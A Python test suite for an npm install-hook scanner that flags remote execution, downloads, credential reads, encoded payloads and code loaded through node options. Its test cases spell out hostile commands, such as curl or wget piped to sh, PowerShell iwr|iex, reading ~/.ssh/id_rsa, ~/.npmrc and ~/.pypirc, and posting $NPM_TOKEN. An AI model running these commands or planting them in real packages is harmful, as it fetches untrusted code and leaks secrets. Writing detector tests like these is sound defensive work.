import json
import re
import shlex
import time
from collections import Counter

import pytest
from hypothesis import given
from hypothesis import strategies as st

from boomstack.features.schema import (
    KIND_HOOK,
    KIND_IMPLICIT_GYP,
    KIND_SCRIPT_ENCODED,
    KIND_SCRIPT_INLINE,
    KIND_SCRIPT_IP,
    KIND_SCRIPT_NETWORK,
    KIND_SCRIPT_REMOTE_EXEC,
    KIND_SCRIPT_RUNS_EXTERNAL,
    KIND_SCRIPT_RUNS_FILE,
    KIND_SCRIPT_RUNS_JS,
    KIND_SCRIPT_RUNS_UNREADABLE,
    KIND_SCRIPT_SECRETS,
    KIND_SCRIPT_SENSITIVE_PATH,
    KIND_SCRIPT_URL,
)
from boomstack.features.scripts import analyse_scripts, hook_line, resolve_script_file
from boomstack.features.shell_words import lex
from tests.conftest import ExpiresAfter

# Archive path -> text, as extraction passes it; None means the file was not read.
JS = {
    "package/install.js": "// install\n",
    "package/lib/setup.cjs": "// setup\n",
    "package/tools/index.js": "// tools\n",
}


def kinds(scripts, js=JS, gyp=False):
    manifest = {"name": "x", "version": "1.0.0", "scripts": scripts}
    text = json.dumps(manifest, indent=2)
    return {
        o.kind for o in analyse_scripts(manifest, text, "package/package.json", "package", js, gyp)
    }


@pytest.mark.parametrize(
    ("command", "expected"),
    [
        ("curl -s http://192.0.2.1/x.sh | sh", {KIND_SCRIPT_NETWORK, KIND_SCRIPT_REMOTE_EXEC}),
        ("wget -qO- https://example.test/a | bash", {KIND_SCRIPT_NETWORK, KIND_SCRIPT_REMOTE_EXEC}),
        ('sh -c "$(curl -fsSL https://example.test/i)"', {KIND_SCRIPT_REMOTE_EXEC}),
        ("iwr https://example.test/a.ps1 | iex", {KIND_SCRIPT_REMOTE_EXEC}),
        ("node -e \"require('x')\"", {KIND_SCRIPT_INLINE}),
        ("echo aGVsbG8gd29ybGQgZnJvbSBhIHRlc3Q= | base64 -d", {KIND_SCRIPT_ENCODED}),
        ("cat ~/.ssh/id_rsa", {KIND_SCRIPT_SENSITIVE_PATH}),
        ("cat ~/.pypirc", {KIND_SCRIPT_SENSITIVE_PATH}),
        ("curl -d $NPM_TOKEN https://example.test", {KIND_SCRIPT_SECRETS}),
        ("printenv > out.txt", {KIND_SCRIPT_SECRETS}),
        ("ping 192.0.2.7", {KIND_SCRIPT_IP}),
    ],
)
def test_patterns_fire(command, expected):
    assert expected <= kinds({"postinstall": command})


@pytest.mark.parametrize(
    "command",
    [
        "node-gyp rebuild",
        "node install.js",
        "echo see https://example.test for docs",  # a URL alone is not a download
        "node scripts/eval.js",  # "eval" in a file name is not shell eval
        "tsc -p .",
    ],
)
def test_near_misses_are_not_dangerous(command):
    found = kinds({"install": command})
    dangerous = {
        KIND_SCRIPT_NETWORK,
        KIND_SCRIPT_REMOTE_EXEC,
        KIND_SCRIPT_INLINE,
        KIND_SCRIPT_SECRETS,
        KIND_SCRIPT_ENCODED,
    }
    assert not found & dangerous
    assert KIND_HOOK in found


# Many packages load their install script like this, so that a failure of it does not matter.
@pytest.mark.parametrize(
    "command",
    [
        "node -e \"require('./x')\"",
        "node -e \"try{require('./x')}catch(e){}\"",
        "node --eval 'try { require(\"./x.js\"); } catch { }' || exit 0",
        "node.exe -e \"require('./x');\" && echo done",
    ],
)
def test_inline_code_that_only_loads_a_file_is_not_hidden(command):
    manifest = {"scripts": {"postinstall": command}}
    files = {"package/x.js": "require('child_process')"}
    found = analyse_scripts(manifest, "", "package/package.json", "package", files, False)
    kinds_found = {o.kind for o in found}
    assert KIND_SCRIPT_INLINE not in kinds_found
    assert KIND_SCRIPT_RUNS_JS in kinds_found


@pytest.mark.parametrize(
    "command",
    [
        "node -e \"require('x')\"",
        "node -e \"require('./x'); run()\"",
        "node -e \"require('./x')(1)\"",
        "node -e \"try{require('./x')}catch(e){run()}\"",
        "node -e \"require('./x')\"';run()'",
        "node -e \"require('./x')\"$MORE",
        'node -e "require(\'./x\')" -e "run()"',
        'node -e "require(\'./x\')" -p "run()"',
        'node -e "require(\'./x\')" && node -e "run()"',
        "node -e \"require('./$NAME')\"",
        "node -e \"require('./`name`')\"",
        "node -p \"require('./x')\"",
    ],
)
def test_other_inline_code_is_reported(command):
    assert KIND_SCRIPT_INLINE in kinds({"postinstall": command})


def test_a_file_that_inline_code_loads_and_that_is_missing_is_reported():
    found = kinds({"postinstall": "node -e \"try{require('./gone')}catch(e){}\""})
    assert KIND_SCRIPT_RUNS_EXTERNAL in found


def test_url_alone_is_recorded_but_is_not_a_download():
    found = kinds({"postinstall": "echo https://example.test"})
    assert KIND_SCRIPT_URL in found
    assert KIND_SCRIPT_NETWORK not in found


def test_download_piped_to_a_file_is_not_remote_exec():
    found = kinds({"postinstall": "curl -o out.tgz https://example.test/a.tgz"})
    assert KIND_SCRIPT_NETWORK in found
    assert KIND_SCRIPT_REMOTE_EXEC not in found


def test_only_install_hooks_count():
    assert kinds({"test": "curl x | sh", "prepare": "node -e 1", "build": "tsc"}) == set()


def test_non_string_scripts_are_ignored():
    manifest = {"scripts": {"postinstall": ["curl", "x"]}}
    assert analyse_scripts(manifest, "{}", "package/package.json", "package", JS, False) == []
    assert (
        analyse_scripts({"scripts": "x"}, "{}", "package/package.json", "package", JS, False) == []
    )


@pytest.mark.parametrize(
    ("command", "target"),
    [
        ("node install.js", "package/install.js"),
        ("node ./install", "package/install.js"),
        ("node --no-warnings lib/setup.cjs", "package/lib/setup.cjs"),
        ("node tools", "package/tools/index.js"),
        ("node.exe install.js && echo done", "package/install.js"),
    ],
)
def test_hook_run_files_are_resolved(command, target):
    manifest = {"scripts": {"postinstall": command}}
    observations = analyse_scripts(manifest, "", "package/package.json", "package", JS, False)
    runs = [o for o in observations if o.kind == KIND_SCRIPT_RUNS_JS]
    assert [o.path for o in runs] == [target]
    assert runs[0].in_script


@pytest.mark.parametrize("argument", ["../outside.js", "/etc/x.js", "C:/x.js", "missing.js"])
def test_hook_files_outside_the_package_are_not_followed(argument):
    assert resolve_script_file("package", argument, {**JS, "outside.js": ""}) is None


def test_the_implicit_build_can_run_a_program_of_the_package():
    texts = {"package/binding.gyp": "{}", "package/node-gyp.cmd": "echo"}
    observations = analyse_scripts({}, "{}", "package/package.json", "package", texts, True)
    assert "package/node-gyp.cmd" in {o.path for o in observations}


def test_binding_gyp_without_install_hooks_is_an_implicit_hook():
    assert KIND_IMPLICIT_GYP in kinds({}, gyp=True)
    assert KIND_IMPLICIT_GYP in kinds({"postinstall": "echo hi"}, gyp=True)
    assert KIND_IMPLICIT_GYP not in kinds({"install": "node-gyp rebuild"}, gyp=True)


@pytest.mark.parametrize("hook", ["install", "preinstall"])
def test_an_empty_script_does_not_hide_that_npm_builds(hook):
    # To npm, an empty script is none, so it still runs node-gyp.
    assert kinds({hook: ""}, gyp=True) == kinds({}, gyp=True)
    assert KIND_HOOK not in kinds({hook: ""})


def test_hook_line_points_at_the_last_scripts_entry():
    text = (
        '{\n  "description": "\\"postinstall\\": x",\n'
        '  "scripts": {\n    "postinstall": "a"\n  }\n}'
    )
    assert hook_line(text, "postinstall") == 4
    assert hook_line("{}", "postinstall") == 0


def observe(scripts, files):
    manifest = {"name": "x", "version": "1.0.0", "scripts": scripts}
    text = json.dumps(manifest, indent=2)
    return analyse_scripts(manifest, text, "package/package.json", "package", files, False)


def test_node_runs_a_file_of_any_extension():
    # node executes payload.dat as JavaScript, so it must be analysed as JavaScript.
    observations = observe({"postinstall": "node payload.dat"}, {"package/payload.dat": "1;"})
    assert [o.path for o in observations if o.kind == KIND_SCRIPT_RUNS_JS] == [
        "package/payload.dat"
    ]


@pytest.mark.parametrize(
    "command",
    [
        "sh setup.sh",
        "bash ./setup.sh",
        "/bin/sh setup.sh",
        "./setup.sh",
        "cmd /c setup.sh",
        "powershell -ExecutionPolicy Bypass -File setup.sh",
        "python3 setup.sh",
        "npm run setup",
        "yarn setup",
        "sh -c 'sh setup.sh'",
    ],
)
def test_script_files_and_npm_scripts_run_by_a_hook_are_followed(command):
    script = "#!/bin/sh\n# fetch the helper\ncurl -s https://example.test/x | sh\n"
    observations = observe(
        {"postinstall": command, "setup": "sh setup.sh"}, {"package/setup.sh": script}
    )
    (remote,) = [o for o in observations if o.kind == KIND_SCRIPT_REMOTE_EXEC]
    assert (remote.path, remote.line, remote.in_script) == ("package/setup.sh", 3, True)
    assert "package/setup.sh" in {o.path for o in observations if o.kind == KIND_SCRIPT_RUNS_FILE}


def test_node_calls_inside_a_followed_script_are_followed():
    files = {"package/setup.sh": "node lib/real.js\n", "package/lib/real.js": "1;"}
    observations = observe({"install": "sh setup.sh"}, files)
    assert "package/lib/real.js" in {o.path for o in observations if o.kind == KIND_SCRIPT_RUNS_JS}


def test_a_hook_that_runs_an_unread_file_is_reported():
    observations = observe({"postinstall": "node bin/run"}, {"package/bin/run": None})
    (unread,) = [o for o in observations if o.kind == KIND_SCRIPT_RUNS_UNREADABLE]
    assert (unread.path, unread.detail) == ("package/package.json", "package/bin/run")


@pytest.mark.parametrize(
    "command",
    ["node ../../evil.js", "node /tmp/x.js", "sh node_modules/dep/x.sh", "./missing.sh"],
)
def test_a_hook_that_runs_code_outside_the_package_is_reported(command):
    found = {o.kind for o in observe({"postinstall": command}, JS)}
    assert KIND_SCRIPT_RUNS_EXTERNAL in found


@pytest.mark.parametrize("command", ["node-gyp rebuild", "node install.js", "tsc -p .", "echo ok"])
def test_ordinary_hooks_are_not_reported_as_unscanned(command):
    found = {o.kind for o in observe({"install": command}, JS)}
    assert not found & {KIND_SCRIPT_RUNS_UNREADABLE, KIND_SCRIPT_RUNS_EXTERNAL}


def test_npm_scripts_that_call_each_other_terminate():
    scripts = {"postinstall": "npm run a", "a": "npm run b", "b": "npm run a && node install.js"}
    observations = observe(scripts, JS)
    assert "package/install.js" in {o.path for o in observations if o.kind == KIND_SCRIPT_RUNS_JS}


def test_deeply_nested_shell_commands_do_not_recurse_without_bound():
    command = "sh -c " * 5000 + "node install.js"
    observe({"postinstall": command}, JS)  # must return, not raise RecursionError


_PIECES = [*"ab=/$-\"' \t\r\x0b\xa0;&|<>()", '\\"', "\\'", "\\ "]


@given(st.lists(st.sampled_from(_PIECES), max_size=40).map("".join))
def test_commands_are_split_as_shlex_splits_them(command):
    lexer = shlex.shlex(command, posix=True, punctuation_chars="();<>|&")
    lexer.whitespace_split = True
    lexer.commenters = ""
    try:
        expected = list(lexer)
    except ValueError:  # a quote that is never closed
        words = re.findall(r"[;&|()<>]+|[^\s;&|()<>]+", command)
        assert lex(command) == [re.sub("[\"']", "", word) for word in words]
    else:
        assert lex(command) == expected


@given(st.lists(st.sampled_from([*_PIECES, "'a\nb'", '"\n"']), max_size=40).map("".join))
def test_the_end_of_a_line_ends_a_command(command):
    try:
        shlex.split(command, posix=True)
    except ValueError:  # a quote or a backslash that goes on in the next line
        return
    assert lex(f"{command}\n{command}") == [*lex(command), ";", *lex(command)]
    assert lex(f"{command} \\\n {command}") == lex(f"{command}   {command}")


def test_other_backslashes_can_be_a_part_of_a_path_and_stay():
    assert lex('C:\\a\\b "C:\\a b" c\\\\d "e\\\\f" \\') == [
        "C:\\a\\b",
        "C:\\a b",
        "c\\\\d",
        "e\\f",
        "\\",
    ]


@pytest.mark.parametrize(
    "line",
    ["a " * 500_000, "'" + "a" * 1_000_000 + "'", "''" * 500_000 + "'", '"' + "\\" * 1_000_000]
    + ["\\ " * 500_000, "\\" * 1_000_000],
    ids=["many words", "one quoted word", "a quote never closed", "one more", "spaces", "signs"],
)
def test_splitting_a_very_long_line_takes_no_time(line):
    started = time.perf_counter()
    lex(line)
    assert time.perf_counter() - started < 5


def test_following_scripts_stops_at_the_deadline_but_every_hook_is_listed():
    manifest = {"scripts": {"preinstall": "sh a.sh", "postinstall": "curl http://192.0.2.1/x"}}
    script = "wget http://192.0.2.1/y\n" + "echo\n" * 1000 + "cat ~/.npmrc\n"

    def found(deadline):
        observations = analyse_scripts(
            manifest,
            "{}",
            "package/package.json",
            "package",
            {"package/a.sh": script},
            False,
            deadline,
        )
        return [(o.kind, o.path) for o in observations]

    everything, partial, nothing = (found(ExpiresAfter(checks)) for checks in (10_000, 100, 0))
    assert (KIND_SCRIPT_NETWORK, "package/a.sh") in partial
    assert (KIND_SCRIPT_SENSITIVE_PATH, "package/a.sh") in everything
    assert (KIND_SCRIPT_SENSITIVE_PATH, "package/a.sh") not in partial
    assert nothing == [(KIND_HOOK, "package/package.json")] * 2


def test_a_script_of_many_commands_gives_a_limited_number_of_observations():
    script = "".join(f"curl http://192.0.2.1/{n}\n/opt/tool{n}\n" for n in range(2_000))
    observations = analyse_scripts(
        {"scripts": {"install": "sh a.sh"}},
        "{}",
        "package/package.json",
        "package",
        {"package/a.sh": script + "sh b.sh\n", "package/b.sh": "printenv\n"},
        False,
    )
    counts = Counter(o.kind for o in observations)
    assert counts[KIND_SCRIPT_NETWORK] == counts[KIND_SCRIPT_RUNS_EXTERNAL] == 100
    # What comes after them is still followed.
    assert counts[KIND_SCRIPT_SECRETS] == 1


def test_many_commands_for_one_secret_do_not_hide_another():
    script = "cat ~/.netrc\necho $NPM_TOKEN\n" * 200 + "cat ~/.pypirc\necho $VAULT_TOKEN\n"
    observations = analyse_scripts(
        {"scripts": {"install": "sh a.sh"}},
        "{}",
        "package/package.json",
        "package",
        {"package/a.sh": script},
        False,
    )
    counts = Counter(o.detail for o in observations)
    assert counts["netrc"] == counts["NPM_TOKEN"] == 100
    assert counts["PyPI"] == counts["VAULT_TOKEN"] == 1


# Options of node decide which code runs. Every command here was run with Node.

LOADED = {
    "package/package.json": '{"name": "x", "imports": {"#p": "./p.txt"}}',
    "package/install.js": "1;",
    "package/p.txt": "require('child_process');",
}


@pytest.mark.parametrize(
    "command",
    [
        "NODE_OPTIONS=--require=./p.txt node install.js",
        "NODE_OPTIONS='-r ./p.txt' node install.js",
        "export NODE_OPTIONS='--no-warnings --import ./p.txt'; node install.js",
        "cross-env NODE_OPTIONS=--require=./p.txt node install.js",
        "set NODE_OPTIONS=-r ./p.txt&& node install.js",
        "npm --node-options='-r ./p.txt' run build",
        "node -r '#p' install.js",
        "node --import './p.txt?v=1' install.js",
        "node --import './%70.txt' install.js",
        "node --entry-url './p.txt?v=1'",
        "node --localstorage-file storage p.txt",
        "node -C custom p.txt",
        "node --env-file=.env p.txt",
        "node -e \"import('./p.txt?v=1')\"",
        "node -e \"require('#p')\"",
        "node -e \"new (require('worker_threads').Worker)('./p.txt')\"",
    ],
)
def test_code_that_an_option_loads_is_followed(command):
    found = observe({"postinstall": command}, LOADED)
    assert "package/p.txt" in {o.path for o in found if o.kind == KIND_SCRIPT_RUNS_JS}


def test_node_runs_the_main_file_of_the_folder_it_is_given():
    files = {**LOADED, "package/package.json": '{"name": "x", "main": "p.txt"}'}
    found = observe({"postinstall": "node ."}, files)
    assert "package/p.txt" in {o.path for o in found if o.kind == KIND_SCRIPT_RUNS_JS}


@pytest.mark.parametrize(
    "command",
    [
        "node --import 'data:text/javascript,import%20\"child_process\"' install.js",
        "node -e \"require('#c')\"",
        "node -r '#c' install.js",
    ],
)
def test_a_module_of_node_that_an_option_loads_is_seen(command):
    files = {**LOADED, "package/package.json": '{"imports": {"#c": "child_process"}}'}
    found = observe({"postinstall": command}, files)
    assert "child_process" in {o.detail for o in found if o.in_script}


@pytest.mark.parametrize(
    ("command", "file", "content"),
    [
        ("node --env-file=e.txt install.js", "e.txt", "A=1\nNODE_OPTIONS=--require=./p.txt\n"),
        ("node --env-file-if-exists e.txt install.js", "e.txt", "NODE_OPTIONS = -r ./p.txt"),
        ("node --experimental-config-file=c.json install.js", "c.json", "{}"),
        ("node --experimental-default-config-file install.js", "node.config.json", "{}"),
        ("node --conditions=types install.js", "install.js", "1;"),
    ],
)
def test_options_that_are_not_read_are_reported(command, file, content):
    found = observe({"postinstall": command}, {**LOADED, f"package/{file}": content})
    assert KIND_SCRIPT_RUNS_UNREADABLE in {o.kind for o in found}


def test_a_missing_file_that_an_option_loads_is_reported():
    found = {o.kind for o in observe({"postinstall": "node -r ./none.js install.js"}, LOADED)}
    assert KIND_SCRIPT_RUNS_EXTERNAL in found


def test_an_environment_file_without_options_is_ordinary():
    files = {**LOADED, "package/e.txt": "PORT=8080\n"}
    found = {o.kind for o in observe({"postinstall": "node --env-file=e.txt install.js"}, files)}
    assert KIND_SCRIPT_RUNS_UNREADABLE not in found


PIECES = ["node", "NODE_OPTIONS=", "-r", "--import", "-C", "--entry-url", "--env-file", "--", "="]
PIECES += ["'", "data:", "data:,x", "#", "#p", "@", "./", "..", "?", "p.txt"]


@given(st.lists(st.sampled_from(PIECES), max_size=12))
def test_any_mix_of_options_ends_in_a_result(words):
    observe({"postinstall": "".join(words)}, LOADED)
    observe({"postinstall": " ".join(words)}, LOADED)
